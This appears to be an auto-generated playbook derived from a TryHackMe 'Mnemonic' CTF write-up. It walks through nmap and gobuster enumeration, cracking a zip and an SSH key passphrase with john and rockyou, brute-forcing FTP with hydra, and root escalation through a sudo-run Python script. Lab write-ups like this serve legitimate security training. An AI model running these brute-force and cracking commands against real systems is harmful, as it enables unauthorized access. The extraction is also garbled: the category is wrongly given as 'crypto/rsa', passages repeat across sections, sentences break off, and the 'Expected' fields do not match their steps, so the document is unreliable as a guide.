# Mnemonic

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-52DE3B912F7E5DC7`
> Repository: xnomas/TryHackMe-Writeups
> Original path: Mnemonic/README.md
> Source: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/Mnemonic/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

Scan with nmap nmap -sC -sV -p- -vv -oN nmap.txt IP Output:

## Concept

Scan with nmap nmap -sC -sV -p- -vv -oN nmap.txt IP Output:

## Objective

Reproduce the documented solution for Mnemonic and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- How many ports are open?
- What is the name of the secret file?
- What is the name of the secret file? (command 2)
- What is the name of the secret file? (command 3)

## Tools

nmap, gobuster, wget, file, john, hydra

## Phases

### analysis: How many ports are open?

Scan with nmap nmap -sC -sV -p- -vv -oN nmap.txt IP Output:

**Expected:** Not shown: 65532 closed ports
Reason: 65532 resets
PORT     STATE SERVICE REASON         VERSION
21/tcp   open  ftp     syn-ack ttl 63 vsftpd 3.0.3
80/tcp   open  http    syn-ack ttl 63 Apache httpd 2.4.29 ((Ubuntu))
| http-methods: 
|_  Supported Methods: POST OPTIONS HEAD GET
| http-robots.txt: 1 disallowed entry 
|_/webmasters/*
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
1337/tcp open  ssh     syn-ack ttl 63 OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 e0:42:c0:a5:7d:42:6f:00:22:f8:c7:54:aa:35:b9:dc (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC+cUIYV9ABbcQFihgqbuJQcxu2FBvx0gwPk5Hn+Eu05zOEpZRYWLq2CRm3++53Ty0R7WgRwayrTTOVt6V7yEkCoElcAycgse/vY+U4bWr4xFX9HMNElYH1UztZnV12il/ep2wVd5nn//z4fOllUZJlGHm3m5zWF/k5yIh+8x7T7tfYNsoJdjUqQvB7IrcKidYxg/hPDWoZ/C+KMXij1n3YXVoDhQwwR66eUF1le90NybORg5ogCfBLSGJQhZhALBLLmxAVOSc4e+nhT/wkhTkHKGzUzW6PzA7fTN3Pgt81+m9vaxVm/j7bXG3RZSzmKlhrmdjEHFUkLmz6bjYu3201
|   256

### analysis: What is the name of the secret file?

On Kali all wordlists can be found in the /usr/share/wordlists/ directory* We can enumerate the website, with gobuster gobuster dir -u http://IP -w common.txt -t 15 output: gobuster dir -u http://IP/webmasters -w common.txt -t 15 output: I ran two instances of gobuster: gobuster dir -u http://IP/webmasters/backups/ -w directory-list-2.3-medium.txt -t 15 -x zip,7z,gzip and gobuster dir -u http://IP/webmasters/backups/ -w directory-list-2.3-medium.txt -t 15 -x js,php,py,txt,html,db And let it go f

```bash
/.hta (Status: 403)
/.htpasswd (Status: 403)
/.htaccess (Status: 403)
/index.html (Status: 200)
/robots.txt (Status: 200)
/server-status (Status: 403)
/webmasters (Status: 301)
```

**Expected:** output: gobuster dir -u http://IP/webmasters -w common.

### analysis: What is the name of the secret file? (command 2)

On Kali all wordlists can be found in the /usr/share/wordlists/ directory* We can enumerate the website, with gobuster gobuster dir -u http://IP -w common.txt -t 15 output: gobuster dir -u http://IP/webmasters -w common.txt -t 15 output: I ran two instances of gobuster: gobuster dir -u http://IP/webmasters/backups/ -w directory-list-2.3-medium.txt -t 15 -x zip,7z,gzip and gobuster dir -u http://IP/webmasters/backups/ -w directory-list-2.3-medium.txt -t 15 -x js,php,py,txt,html,db And let it go f

```bash
/.hta (Status: 403)
/.htpasswd (Status: 403)
/.htaccess (Status: 403)
/admin (Status: 301)
/backups (Status: 301)
/index.html (Status: 200)
```

**Expected:** output: gobuster dir -u http://IP/webmasters -w common.

### analysis: What is the name of the secret file? (command 3)

On Kali all wordlists can be found in the /usr/share/wordlists/ directory* We can enumerate the website, with gobuster gobuster dir -u http://IP -w common.txt -t 15 output: gobuster dir -u http://IP/webmasters -w common.txt -t 15 output: I ran two instances of gobuster: gobuster dir -u http://IP/webmasters/backups/ -w directory-list-2.3-medium.txt -t 15 -x zip,7z,gzip and gobuster dir -u http://IP/webmasters/backups/ -w directory-list-2.3-medium.txt -t 15 -x js,php,py,txt,html,db And let it go f

```bash
john --wordlists=rockyou.txt ziphash

Using default input encoding: UTF-8
Loaded 1 password hash (PKZIP [32/64])
Will run 3 OpenMP threads
Press 'q' or Ctrl-C to abort, almost any other key for status
00385007         (backups.zip/backups/note.txt)
1g 0:00:00:02 DONE (2021-01-09 05:05) 0.4291g/s 6122Kp/s 6122Kc/s 6122KC/s 00661690..00257gbjr
Use the "--show" option to display all of the cracked passwords reliably
Session completed
```

**Expected:** output: gobuster dir -u http://IP/webmasters -w common.

### analysis: Credentials

Inside the note.txt file we have a message:

Documented artifact:
@vill

James new ftp username: *****
we have to work hard

### analysis: ftp password?

Time for some hydra Use the following syntax hydra -l USER_FROM_NOTE -P rockyou.txt IP ftp -V -f -t 15 obviously, you will have to replace the options that are specific to you. Sometimes it reducing the number of threads to maybe 4 works better. See for yourself. Now that we have the password, lets login! wget -r ftp://[user]:[password]@IP/ now lets look for all the files, we can use find to achieve this. cd IP; find . -type f

```bash
./data-4/id_rsa
./data-4/not.txt
./.bash_logout
./.profile
./.bashrc
```

**Expected:** ftp> ls

drwxr-xr-x    2 0        0            4096 Jul 13 21:16 data-1
drwxr-xr-x    2 0        0            4096 Jul 13 21:17 data-10
drwxr-xr-x    2 0        0            4096 Jul 13 21:16 data-2
drwxr-xr-x    2 0        0            4096 Jul 13 21:16 data-3
drwxr-xr-x    4 0        0            4096 Jul 14 18:05 data-4
drwxr-xr-x    2 0        0            4096 Jul 13 21:16 data-5
drwxr-xr-x    2 0        0            4096 Jul 13 21:17 data-6
drwxr-xr-x    2 0        0            4096 Jul 13 21:17 data-7
drwxr-xr-x    2 0        0            4096 Jul 13 21:17 data-8
drwxr-xr-x    2 0        0            4096 Jul 13 21:17 data-9

### analysis: ssh password?

Why do we even need one? We have the ssh key! Just slap some chmod 600 on it and we can connect right? Wrong.

```bash
john --wordlist=rockyou.txt sshhash

john --show sshhash
```

**Expected:** Enter passphrase for key '{target_ip}/data-4/id_rsa':

### flag_recovery: root.txt

we are condor, how can we escalate to root? check sudo -l. We can run examplecode.py as sudo, interesting, lets do it! So it's a lie, can we see the source code?? cat /bin/examplecode.py and we see something interesting. When we quit with 0, there is more than one option. Using . we get command execution with root permissions. Think how to get a shell and the flag is yours! (maybe hash it first :) )

Documented artifact:
------------information systems script beta--------
	---------------------------------------------------
	---------------------------------------------------
	---------------------------------------------------
	---------------------------------------------------
	---------------------------------------------------
	---------------------------------------------------
	----------------@author villwocki------------------

Running...

	#Network Connections   [1]

	#Show İfconfig         [2]

	#Show ip route         [3]

	#Show Os-release       [4]

        #Root Shell Spawn      [5]           

        #Print date            [6]

	#Exit                  [0]

	

Select:5

Running
.......
System rebooting....
Connection to {target_ip} closed by remote host.
Connection to {target_ip} closed.

**Expected:** we see the source code?? cat /bin/examplecode.

## Source

- Repository: `xnomas/TryHackMe-Writeups`
- Path: `Mnemonic/README.md`
- Commit: `32b0e52657a746cd5ceeb229f0b1c4faa27e68b1`
- URL: https://github.com/xnomas/TryHackMe-Writeups/blob/32b0e52657a746cd5ceeb229f0b1c4faa27e68b1/Mnemonic/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
